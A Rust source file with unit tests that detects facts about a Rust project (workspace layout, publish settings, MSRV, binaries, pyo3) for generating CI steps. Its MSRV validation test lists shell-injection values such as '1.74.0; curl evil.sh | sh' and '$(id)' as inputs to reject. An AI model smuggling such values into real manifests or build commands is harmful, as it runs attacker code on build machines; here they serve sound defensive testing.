use crate::config::android::is_toolchain_version;
use cargo_toml::Manifest;
use std::fs;
use std::path::{Path, PathBuf};

/// Facts about a Rust project (root Cargo.toml)
#[derive(Debug, Clone, Default)]
pub struct RustFacts {
    pub is_workspace: bool,
    /// The root manifest is a package and a workspace at once and names no
    /// `default-members`, so a cargo command run there leaves out every
    /// member but the root package unless it is told `--workspace`
    pub root_hides_members: bool,
    /// The root package exists and is not `publish = false`
    pub publishable: bool,
    /// A bare `cargo publish` of the root package goes to crates.io. Not so
    /// when `publish` lists only other registries — cargo picks a sole listed
    /// registry by itself, and refuses to guess between several — or lists
    /// crates.io beside others, where it wants `--registry` too.
    pub publishes_to_crates_io: bool,
    pub package_name: Option<String>,
    /// The `rust-version` of the root package (of `[workspace.package]` for a
    /// virtual workspace), if declared and well-formed
    pub msrv: Option<String>,
    /// The root manifest declares at least one feature
    pub has_features: bool,
    /// The root package is a library crate ([lib] section or src/lib.rs)
    pub is_library: bool,
    /// The root package has at least one binary target: a `[[bin]]`
    /// section, or (unless `autobins = false`) a `src/main.rs` or anything
    /// under `src/bin/`. A crate is commonly both: a library with a thin
    /// `src/main.rs` over it still builds an executable. For a virtual
    /// workspace, one of the members a root `cargo build` builds has one.
    pub has_binaries: bool,
    /// The channel the project's rust-toolchain.toml pins, verbatim, see
    /// [`pinned_channel`]
    pub pinned_channel: Option<String>,
    /// The project's rustfmt.toml only takes full effect on a nightly, see
    /// [`formats_on_nightly`]
    pub formats_on_nightly: bool,
    /// The project builds against Python, see [`uses_pyo3`]
    pub uses_pyo3: bool,
}

/// The options a stable rustfmt takes (`rustfmt --help=config`, 1.12)
const STABLE_RUSTFMT_OPTIONS: [&str; 30] = [
    "array_width",
    "attr_fn_like_width",
    "chain_width",
    "disable_all_formatting",
    "edition",
    "fn_args_layout",
    "fn_call_width",
    "fn_params_layout",
    "force_explicit_abi",
    "hard_tabs",
    "hex_literal_case",
    "match_arm_leading_pipes",
    "match_block_trailing_comma",
    "max_width",
    "merge_derives",
    "newline_style",
    "print_misformatted_file_names",
    "remove_nested_parens",
    "reorder_imports",
    "reorder_modules",
    "short_array_element_width_threshold",
    "single_line_if_else_max_width",
    "single_line_let_else_max_width",
    "struct_lit_width",
    "struct_variant_width",
    "style_edition",
    "tab_spaces",
    "use_field_init_shorthand",
    "use_small_heuristics",
    "use_try_shorthand",
];

/// Whether the project's rustfmt configuration sets an option that isn't
/// stable, like `imports_granularity`. A stable rustfmt warns about those,
/// formats without them, and so rejects what a nightly one wrote. An option
/// stabilized since still counts: a nightly takes it as well.
fn formats_on_nightly(path: &Path) -> bool {
    // rustfmt reads the first of the two it finds
    [".rustfmt.toml", "rustfmt.toml"]
        .iter()
        .find_map(|name| fs::read_to_string(path.join(name)).ok())
        .and_then(|config| config.parse::<toml::Table>().ok())
        .is_some_and(|config| {
            config.keys().any(|key| !STABLE_RUSTFMT_OPTIONS.contains(&key.as_str()))
        })
}

/// The toolchain channel ("1.88", "nightly-2026-01-01") pinned by the
/// project's toolchain file, which rustup prefers over its default toolchain
/// for every cargo run in the project. Like rustup, this reads
/// `rust-toolchain` before `rust-toolchain.toml` and takes a bare channel on
/// a line of its own in the former. A file that only lists components or
/// targets pins nothing.
fn pinned_channel(path: &Path) -> Option<String> {
    let bare = fs::read_to_string(path.join("rust-toolchain")).ok();
    if let Some(channel) = bare.as_deref().map(str::trim) {
        if !channel.is_empty() && channel.lines().count() == 1 {
            return Some(channel.to_string());
        }
    }
    bare.or_else(|| fs::read_to_string(path.join("rust-toolchain.toml")).ok())?
        .parse::<toml::Table>()
        .ok()?
        .get("toolchain")?
        .get("channel")?
        .as_str()
        .map(str::to_string)
}

/// Whether `src/bin/` holds an auto-discovered binary target: a `.rs` file,
/// or a directory with a `main.rs` in it
fn has_bin_dir_targets(path: &Path) -> bool {
    let Ok(entries) = fs::read_dir(path.join("src/bin")) else {
        return false;
    };
    entries.flatten().any(|entry| {
        let path = entry.path();
        if path.is_dir() {
            path.join("main.rs").is_file()
        } else {
            path.extension().is_some_and(|ext| ext == "rs")
        }
    })
}

/// Whether the package in `manifest` (read from `path`) has a binary target.
/// `from_str` never looks at the filesystem, so `manifest.bin` holds only the
/// explicit `[[bin]]` sections; the targets cargo would discover on its own
/// are found here the same way it does.
fn package_has_binaries(manifest: &Manifest, path: &Path) -> bool {
    !manifest.bin.is_empty()
        || manifest.package.as_ref().is_some_and(|p| p.autobins)
            && (path.join("src/main.rs").is_file() || has_bin_dir_targets(path))
}

/// Whether a plain `cargo build` at the root of this virtual workspace builds
/// a binary: one of its `default-members`, or of its `members` if it names no
/// defaults, has a binary target. Entries are expanded with the crate cargo
/// itself uses for them. Whatever can't be told for sure — an entry that
/// matches no manifest, a manifest that is unreadable — counts as a binary,
/// which keeps the build job rather than dropping one that would have had
/// something to upload.
fn workspace_has_binaries(root: &Path, workspace: &cargo_toml::Workspace) -> bool {
    let patterns = if workspace.default_members.is_empty() {
        &workspace.members
    } else {
        &workspace.default_members
    };
    let excluded = |manifest: &Path| {
        workspace
            .exclude
            .iter()
            .any(|e| manifest.starts_with(root.join(e.trim_start_matches("./"))))
    };
    // The project's own path is not part of the pattern
    let escaped_root = PathBuf::from(glob::Pattern::escape(&root.to_string_lossy()));
    patterns.iter().any(|pattern| {
        let pattern = escaped_root.join(pattern).join("Cargo.toml");
        let manifests: Vec<PathBuf> = glob::glob(&pattern.to_string_lossy())
            .into_iter()
            .flatten()
            .flatten()
            .collect();
        manifests.is_empty()
            || manifests.iter().filter(|m| !excluded(m)).any(|path| {
                fs::read_to_string(path)
                    .ok()
                    .and_then(|contents| Manifest::from_str(&contents).ok())
                    .is_none_or(|manifest| {
                        package_has_binaries(&manifest, path.parent().unwrap_or(root))
                    })
            })
    })
}

/// Whether building the project at `path` compiles pyo3, whose build script
/// runs a Python interpreter to learn what to link against. Cargo.lock lists it
/// for every member and through any dependency; a project that commits none has
/// to name it in the root manifest.
fn uses_pyo3(path: &Path, manifest: &Manifest) -> bool {
    let locked = fs::read_to_string(path.join("Cargo.lock"))
        .is_ok_and(|lock| lock.lines().any(|line| line == "name = \"pyo3-build-config\""));
    let shared = manifest.workspace.as_ref().map(|w| &w.dependencies);
    locked
        || [&manifest.dependencies, &manifest.build_dependencies, &manifest.dev_dependencies]
            .into_iter()
            .chain(shared)
            .flat_map(|dependencies| dependencies.keys())
            .any(|name| matches!(name.as_str(), "pyo3" | "pyo3-ffi" | "pyo3-build-config"))
}

pub(super) fn gather(path: &Path) -> Option<RustFacts> {
    let contents = fs::read_to_string(path.join("Cargo.toml")).ok()?;
    let mut manifest = Manifest::from_str(&contents).ok()?;

    // A root package that is also the workspace root commonly takes
    // `rust-version.workspace = true` (and `publish`) from its own
    // `[workspace.package]`. `from_str` leaves those unresolved, which would
    // hide the MSRV from detection; resolve them from this same file only —
    // detection reads the project, not whatever workspace lies above it.
    if let Some(template) = manifest.workspace.as_ref().and_then(|w| w.package.clone()) {
        if let Some(package) = manifest.package.as_mut() {
            if let Some(rust_version) = &template.rust_version {
                if let Some(inheritable) = package.rust_version.as_mut() {
                    inheritable.inherit(rust_version);
                }
            }
            package.publish.inherit(&template.publish);
        }
    }

    let package = manifest.package.as_ref();
    let publish = package.map(|p| p.publish.get());
    let publishable = match publish {
        None => false,
        Some(Ok(cargo_toml::Publish::Flag(flag))) => *flag,
        Some(Ok(cargo_toml::Publish::Registry(registries))) => !registries.is_empty(),
        // Inherited from a workspace outside this manifest; assume publishable
        Some(Err(_)) => true,
    };
    let publishes_to_crates_io = match publish {
        Some(Ok(cargo_toml::Publish::Registry(registries))) => {
            matches!(registries.as_slice(), [only] if only == "crates-io")
        }
        _ => publishable,
    };

    // The rust-msrv rule bakes this fact into `rustup toolchain install
    // {msrv}` and `cargo +{msrv} check`, so a manifest from a repository we
    // did not write gets to put text in a generated `run:` step. Anything but
    // a bare version is either one no toolchain could resolve or shell being
    // smuggled in, and in both cases the fact is better off absent — the
    // rule falls back to reading the version in shell, where it stays quoted.
    //
    // A virtual workspace has no root package to declare one; its
    // `[workspace.package]` rust-version is the version every member that
    // inherits it builds with, and the one `cargo +{msrv} check` at the root
    // checks them all against.
    let msrv = match package {
        Some(p) => p.rust_version.as_ref().and_then(|v| v.get().ok()),
        None => manifest
            .workspace
            .as_ref()
            .and_then(|w| w.package.as_ref())
            .and_then(|template| template.rust_version.as_ref()),
    }
    .filter(|v| is_toolchain_version(v))
    .cloned();

    // `cargo build` at the root of a virtual workspace builds its members,
    // so their binaries are the root's
    let has_binaries = match (&manifest.workspace, package) {
        (Some(workspace), None) => workspace_has_binaries(path, workspace),
        _ => package_has_binaries(&manifest, path),
    };

    Some(RustFacts {
        is_workspace: manifest.workspace.is_some(),
        root_hides_members: package.is_some()
            && manifest
                .workspace
                .as_ref()
                .is_some_and(|w| w.default_members.is_empty()),
        publishable,
        publishes_to_crates_io,
        package_name: package.map(|p| p.name().to_string()),
        msrv,
        has_features: !manifest.features.is_empty(),
        is_library: manifest.lib.is_some() || path.join("src/lib.rs").is_file(),
        has_binaries,
        pinned_channel: pinned_channel(path),
        formats_on_nightly: formats_on_nightly(path),
        uses_pyo3: uses_pyo3(path, &manifest),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use tempfile::tempdir;

    fn facts_for(cargo_toml: &str) -> Option<RustFacts> {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Cargo.toml"), cargo_toml).unwrap();
        gather(dir.path())
    }

    #[test]
    fn test_no_cargo_toml() {
        let dir = tempdir().unwrap();
        assert!(gather(dir.path()).is_none());
    }

    #[test]
    fn test_pyo3_is_found_in_the_manifest_or_the_lockfile() {
        let package = "[package]\nname = \"a\"\nversion = \"0.1.0\"\n";
        let uses_pyo3 = |tables: &str| facts_for(&format!("{package}{tables}")).unwrap().uses_pyo3;
        assert!(uses_pyo3("[dependencies]\npyo3 = { version = \"0.30\", optional = true }\n"));
        assert!(uses_pyo3("[dependencies]\npyo3-ffi = \"0.30\"\n"));
        assert!(uses_pyo3("[build-dependencies]\npyo3-build-config = \"0.30\"\n"));
        assert!(uses_pyo3("[workspace.dependencies]\npyo3 = \"0.30\"\n"));
        assert!(!uses_pyo3("[dependencies]\nserde = \"1\"\n"));

        // A dependency of a member, or of another dependency
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Cargo.toml"), "[workspace]\nmembers = [\"py\"]\n").unwrap();
        let lock = |name: &str| {
            let lock = format!("version = 4\n\n[[package]]\nname = \"{name}\"\nversion = \"0.30.1\"\n");
            fs::write(dir.path().join("Cargo.lock"), lock).unwrap();
            gather(dir.path()).unwrap().uses_pyo3
        };
        assert!(lock("pyo3-build-config"));
        assert!(!lock("serde"));
    }

    #[test]
    fn test_unstable_rustfmt_options_need_a_nightly() {
        let needs_nightly = |files: &[(&str, &str)]| {
            let dir = tempdir().unwrap();
            fs::write(dir.path().join("Cargo.toml"), "[workspace]\n").unwrap();
            for (name, contents) in files {
                fs::write(dir.path().join(name), contents).unwrap();
            }
            gather(dir.path()).unwrap().formats_on_nightly
        };
        const STABLE: &str = "edition = \"2024\"\nmax_width = 100\nuse_try_shorthand = true\n\
                              # imports_granularity = \"Crate\"\n";
        const UNSTABLE: &str = "max_width = 100\ngroup_imports = \"StdExternalCrate\"\n";
        assert!(!needs_nightly(&[]));
        assert!(!needs_nightly(&[("rustfmt.toml", "")]));
        assert!(!needs_nightly(&[("rustfmt.toml", STABLE)]));
        assert!(needs_nightly(&[("rustfmt.toml", UNSTABLE)]));
        assert!(needs_nightly(&[(".rustfmt.toml", UNSTABLE)]));
        // rustfmt never looks at the second one
        assert!(!needs_nightly(&[(".rustfmt.toml", STABLE), ("rustfmt.toml", UNSTABLE)]));
        // rustfmt fails on it, whichever toolchain it comes from
        assert!(!needs_nightly(&[("rustfmt.toml", "group_imports =\n")]));
    }

    #[test]
    fn test_package_is_publishable() {
        let facts = facts_for("[package]\nname = \"lib\"\nversion = \"0.1.0\"\n").unwrap();
        assert!(facts.publishable);
        assert!(!facts.is_workspace);
        assert_eq!(facts.package_name.as_deref(), Some("lib"));
    }

    #[test]
    fn test_publish_false_is_not_publishable() {
        let facts =
            facts_for("[package]\nname = \"app\"\nversion = \"0.1.0\"\npublish = false\n")
                .unwrap();
        assert!(!facts.publishable);
        assert!(!facts.publishes_to_crates_io);
    }

    #[test]
    fn test_publish_registry_list_decides_crates_io() {
        for (publish, publishable, crates_io) in [
            // No `publish` key is crates.io
            ("", true, true),
            ("publish = true\n", true, true),
            (r#"publish = ["crates-io"]"#, true, true),
            // cargo publishes to a sole listed registry by itself, so
            // crates.io never sees the crate
            (r#"publish = ["my-registry"]"#, true, false),
            // and with several it refuses to run without `--registry`
            (r#"publish = ["crates-io", "my-registry"]"#, true, false),
            ("publish = []\n", false, false),
        ] {
            let facts = facts_for(&format!(
                "[package]\nname = \"lib\"\nversion = \"0.1.0\"\n{publish}\n"
            ))
            .unwrap();
            assert_eq!(facts.publishable, publishable, "{publish}");
            assert_eq!(facts.publishes_to_crates_io, crates_io, "{publish}");
        }

        // A virtual workspace has no package to publish
        let facts = facts_for("[workspace]\nmembers = [\"a\"]\n").unwrap();
        assert!(!facts.publishes_to_crates_io);
    }

    #[test]
    fn test_msrv_from_rust_version() {
        let facts = facts_for(
            "[package]\nname = \"lib\"\nversion = \"0.1.0\"\nrust-version = \"1.74.0\"\n",
        )
        .unwrap();
        assert_eq!(facts.msrv.as_deref(), Some("1.74.0"));

        let facts = facts_for("[package]\nname = \"lib\"\nversion = \"0.1.0\"\n").unwrap();
        assert_eq!(facts.msrv, None);

        // Two components are as valid as three
        let facts =
            facts_for("[package]\nname = \"lib\"\nversion = \"0.1.0\"\nrust-version = \"1.74\"\n")
                .unwrap();
        assert_eq!(facts.msrv.as_deref(), Some("1.74"));
    }

    #[test]
    fn test_msrv_inherited_from_own_workspace_package() {
        let facts = facts_for(
            "[workspace]\nmembers = [\"a\"]\n\n[workspace.package]\nrust-version = \"1.80\"\npublish = false\n\n\
             [package]\nname = \"root\"\nversion = \"0.1.0\"\nrust-version.workspace = true\npublish.workspace = true\n",
        )
        .unwrap();
        assert_eq!(facts.msrv.as_deref(), Some("1.80"));
        assert!(!facts.publishable);

        // The inherited value is held to the same standard as a direct one
        let facts = facts_for(
            "[workspace]\n\n[workspace.package]\nrust-version = \"$(id)\"\n\n\
             [package]\nname = \"root\"\nversion = \"0.1.0\"\nrust-version.workspace = true\n",
        )
        .unwrap();
        assert_eq!(facts.msrv, None);
    }

    #[test]
    fn test_msrv_inherited_from_outer_workspace_is_absent() {
        // The workspace isn't in this manifest, so there is nothing to read
        let facts = facts_for(
            "[package]\nname = \"member\"\nversion = \"0.1.0\"\nrust-version.workspace = true\npublish.workspace = true\n",
        )
        .unwrap();
        assert_eq!(facts.msrv, None);
        assert!(facts.publishable);
    }

    #[test]
    fn test_malformed_rust_version_is_absent() {
        // The rule interpolates this fact into a shell command, so anything
        // that isn't a bare version must not become a fact — the rest of the
        // manifest is still read
        for rust_version in [
            "1.74.0; curl evil.sh | sh",
            "1.74.0 --profile minimal",
            "$(id)",
            ">=1.74",
            "1.74.0-nightly",
            "stable",
            "1.2.3.4",
            "",
        ] {
            let facts = facts_for(&format!(
                "[package]\nname = \"lib\"\nversion = \"0.1.0\"\nrust-version = \"{rust_version}\"\n"
            ))
            .unwrap();
            assert_eq!(facts.msrv, None, "rust-version {rust_version:?}");
            assert_eq!(facts.package_name.as_deref(), Some("lib"));
        }
    }

    #[test]
    fn test_pinned_channel_from_the_toolchain_file() {
        let toml = |channel: &str| format!("[toolchain]\nchannel = \"{channel}\"\n");
        for (files, expected) in [
            (vec![], None),
            (vec![("rust-toolchain.toml", toml("1.88"))], Some("1.88")),
            // The older name takes either format
            (vec![("rust-toolchain", toml("beta"))], Some("beta")),
            (vec![("rust-toolchain", "1.88.0\n".to_string())], Some("1.88.0")),
            // and is the one rustup reads when both are there
            (
                vec![
                    ("rust-toolchain", "1.88.0\n".to_string()),
                    ("rust-toolchain.toml", toml("nightly")),
                ],
                Some("1.88.0"),
            ),
            // Components alone leave the default toolchain in effect
            (
                vec![(
                    "rust-toolchain.toml",
                    "[toolchain]\ncomponents = [\"clippy\"]\n".to_string(),
                )],
                None,
            ),
            (vec![("rust-toolchain.toml", "not toml".to_string())], None),
        ] {
            let dir = tempdir().unwrap();
            fs::write(
                dir.path().join("Cargo.toml"),
                "[package]\nname = \"a\"\nversion = \"0.1.0\"\n",
            )
            .unwrap();
            for (name, contents) in &files {
                fs::write(dir.path().join(name), contents).unwrap();
            }
            let facts = gather(dir.path()).unwrap();
            assert_eq!(facts.pinned_channel.as_deref(), expected, "{files:?}");
        }
    }

    #[test]
    fn test_has_features() {
        let facts = facts_for(
            "[package]\nname = \"lib\"\nversion = \"0.1.0\"\n\n[features]\nfoo = []\n",
        )
        .unwrap();
        assert!(facts.has_features);

        let facts = facts_for("[package]\nname = \"lib\"\nversion = \"0.1.0\"\n").unwrap();
        assert!(!facts.has_features);
    }

    #[test]
    fn test_library_detected_from_lib_rs() {
        let dir = tempdir().unwrap();
        fs::write(
            dir.path().join("Cargo.toml"),
            "[package]\nname = \"lib\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        assert!(!gather(dir.path()).unwrap().is_library);

        fs::create_dir(dir.path().join("src")).unwrap();
        fs::write(dir.path().join("src/lib.rs"), "").unwrap();
        assert!(gather(dir.path()).unwrap().is_library);
    }

    #[test]
    fn test_library_detected_from_lib_section() {
        let facts = facts_for(
            "[package]\nname = \"lib\"\nversion = \"0.1.0\"\n\n[lib]\nname = \"foo\"\n",
        )
        .unwrap();
        assert!(facts.is_library);
    }

    #[test]
    fn test_binaries_detected_from_main_rs_and_bin_dir() {
        let dir = tempdir().unwrap();
        let manifest = "[package]\nname = \"app\"\nversion = \"0.1.0\"\n";
        fs::write(dir.path().join("Cargo.toml"), manifest).unwrap();
        fs::create_dir_all(dir.path().join("src/bin")).unwrap();
        assert!(!gather(dir.path()).unwrap().has_binaries);

        // A library with a thin src/main.rs over it is still a binary crate
        fs::write(dir.path().join("src/lib.rs"), "").unwrap();
        fs::write(dir.path().join("src/main.rs"), "fn main() {}").unwrap();
        let facts = gather(dir.path()).unwrap();
        assert!(facts.is_library);
        assert!(facts.has_binaries);

        fs::remove_file(dir.path().join("src/main.rs")).unwrap();
        assert!(!gather(dir.path()).unwrap().has_binaries);

        // src/bin/<name>.rs and src/bin/<name>/main.rs are both targets;
        // anything else in there is not
        fs::write(dir.path().join("src/bin/notes.txt"), "").unwrap();
        assert!(!gather(dir.path()).unwrap().has_binaries);
        fs::write(dir.path().join("src/bin/tool.rs"), "fn main() {}").unwrap();
        assert!(gather(dir.path()).unwrap().has_binaries);
        fs::remove_file(dir.path().join("src/bin/tool.rs")).unwrap();
        fs::create_dir(dir.path().join("src/bin/nested")).unwrap();
        assert!(!gather(dir.path()).unwrap().has_binaries);
        fs::write(dir.path().join("src/bin/nested/main.rs"), "fn main() {}").unwrap();
        assert!(gather(dir.path()).unwrap().has_binaries);
    }

    #[test]
    fn test_binaries_detected_from_bin_section() {
        // An explicit target counts wherever its source lives
        let facts = facts_for(
            "[package]\nname = \"app\"\nversion = \"0.1.0\"\n\n[[bin]]\nname = \"tool\"\npath = \"tools/tool.rs\"\n",
        )
        .unwrap();
        assert!(facts.has_binaries);
    }

    #[test]
    fn test_autobins_false_hides_main_rs() {
        let dir = tempdir().unwrap();
        fs::write(
            dir.path().join("Cargo.toml"),
            "[package]\nname = \"app\"\nversion = \"0.1.0\"\nautobins = false\n",
        )
        .unwrap();
        fs::create_dir(dir.path().join("src")).unwrap();
        fs::write(dir.path().join("src/main.rs"), "fn main() {}").unwrap();
        assert!(!gather(dir.path()).unwrap().has_binaries);
    }

    #[test]
    fn test_workspace_without_root_package() {
        let facts = facts_for("[workspace]\nmembers = [\"a\", \"b\"]\n").unwrap();
        assert!(facts.is_workspace);
        assert_eq!(facts.package_name, None);
        assert!(!facts.publishable);
        // Members that aren't there might be binaries
        assert!(facts.has_binaries);
    }

    /// A virtual workspace at a fresh root whose `[workspace]` table is
    /// `table`, with a package at each `(dir, source file)` of `members`
    fn workspace(table: &str, members: &[(&str, &str)]) -> tempfile::TempDir {
        let dir = tempdir().unwrap();
        fs::write(
            dir.path().join("Cargo.toml"),
            format!("[workspace]\n{table}"),
        )
        .unwrap();
        for (member, source) in members {
            let member = dir.path().join(member);
            fs::create_dir_all(member.join("src/bin")).unwrap();
            let manifest = "[package]\nname = \"m\"\nversion = \"0.1.0\"\n";
            fs::write(member.join("Cargo.toml"), manifest).unwrap();
            fs::write(member.join(source), "").unwrap();
        }
        dir
    }

    #[test]
    fn test_virtual_workspace_binaries_come_from_its_members() {
        let has_binaries = |table: &str, members: &[(&str, &str)]| {
            gather(workspace(table, members).path())
                .unwrap()
                .has_binaries
        };

        // Libraries only: `cargo build --release` produces no executable
        let libs = [("crates/a", "src/lib.rs"), ("crates/b", "src/lib.rs")];
        assert!(!has_binaries(
            r#"members = ["crates/a", "crates/b"]"#,
            &libs
        ));
        assert!(!has_binaries(r#"members = ["crates/*"]"#, &libs));

        // One binary member is enough, listed or matched
        let mixed = [("crates/a", "src/lib.rs"), ("crates/cli", "src/main.rs")];
        assert!(has_binaries(
            r#"members = ["crates/a", "crates/cli"]"#,
            &mixed
        ));
        assert!(has_binaries(r#"members = ["crates/*"]"#, &mixed));
        assert!(has_binaries(r#"members = ["crates/c?i"]"#, &mixed));
        assert!(!has_binaries(r#"members = ["crates/a*"]"#, &mixed));
        assert!(has_binaries(r#"members = ["crates/[a-c]*"]"#, &mixed));
        assert!(!has_binaries(r#"members = ["crates/[ab]"]"#, &mixed));
        assert!(has_binaries(r#"members = ["**/cli"]"#, &mixed));
        assert!(!has_binaries(r#"members = ["**/a"]"#, &mixed));
        let bin_dir = [("tools/x", "src/bin/x.rs")];
        assert!(has_binaries(r#"members = ["./tools/*/"]"#, &bin_dir));

        // ...unless the root build doesn't build it
        let defaults = "members = [\"crates/*\"]\ndefault-members = [\"crates/a\"]";
        assert!(!has_binaries(defaults, &mixed));
        let exclude = "members = [\"crates/*\"]\nexclude = [\"crates/cli\"]";
        assert!(!has_binaries(exclude, &mixed));

        // A glob match without a manifest is not a member
        let dir = workspace(r#"members = ["crates/*"]"#, &libs);
        fs::create_dir_all(dir.path().join("crates/docs/src")).unwrap();
        fs::write(dir.path().join("crates/docs/src/main.rs"), "").unwrap();
        assert!(!gather(dir.path()).unwrap().has_binaries);

        // What can't be told counts as a binary: a member that isn't there,
        // a pattern that is invalid or matches nothing, a manifest that
        // doesn't parse
        assert!(has_binaries(
            r#"members = ["crates/a", "crates/gone"]"#,
            &libs
        ));
        let dir = workspace(r#"members = ["crates/*"]"#, &libs);
        fs::write(dir.path().join("crates/b/Cargo.toml"), "not toml [").unwrap();
        assert!(gather(dir.path()).unwrap().has_binaries);
        assert!(has_binaries(r#"members = ["crates/[ab"]"#, &libs));
        assert!(has_binaries(r#"members = ["gone/*"]"#, &libs));
    }

    #[test]
    fn test_project_path_is_not_part_of_the_member_glob() {
        let dir = tempdir().unwrap();
        let root = dir.path().join("app [v2]*");
        fs::create_dir_all(root.join("crates/a/src")).unwrap();
        fs::write(
            root.join("Cargo.toml"),
            "[workspace]\nmembers = [\"crates/*\"]\n",
        )
        .unwrap();
        fs::write(
            root.join("crates/a/Cargo.toml"),
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::write(root.join("crates/a/src/lib.rs"), "").unwrap();
        // An unmatched root would leave the entry empty, which counts as one
        assert!(!gather(&root).unwrap().has_binaries);
    }

    #[test]
    fn test_root_package_binaries_ignore_members() {
        // `cargo build` at a root package builds that package, not the
        // other members
        let root = "members = [\"cli\"]\n\n[package]\nname = \"root\"\nversion = \"0.1.0\"\n";
        let dir = workspace(root, &[("cli", "src/main.rs")]);
        fs::create_dir(dir.path().join("src")).unwrap();
        fs::write(dir.path().join("src/lib.rs"), "").unwrap();
        assert!(!gather(dir.path()).unwrap().has_binaries);
    }

    #[test]
    fn test_msrv_of_virtual_workspace_from_workspace_package() {
        let facts = facts_for(
            "[workspace]\nmembers = [\"a\", \"b\"]\n\n[workspace.package]\nrust-version = \"1.75\"\n",
        )
        .unwrap();
        assert_eq!(facts.package_name, None);
        assert_eq!(facts.msrv.as_deref(), Some("1.75"));

        // Held to the same standard as a package's own rust-version
        let facts = facts_for(
            "[workspace]\nmembers = [\"a\"]\n\n[workspace.package]\nrust-version = \"$(id)\"\n",
        )
        .unwrap();
        assert_eq!(facts.msrv, None);

        let facts = facts_for("[workspace]\nmembers = [\"a\"]\n").unwrap();
        assert_eq!(facts.msrv, None);
    }

    #[test]
    fn test_root_package_without_msrv_ignores_workspace_template() {
        // The root package is what gets checked; a template it doesn't
        // inherit from says nothing about it
        let facts = facts_for(
            "[workspace]\n\n[workspace.package]\nrust-version = \"1.80\"\n\n\
             [package]\nname = \"root\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        assert_eq!(facts.msrv, None);
    }
}
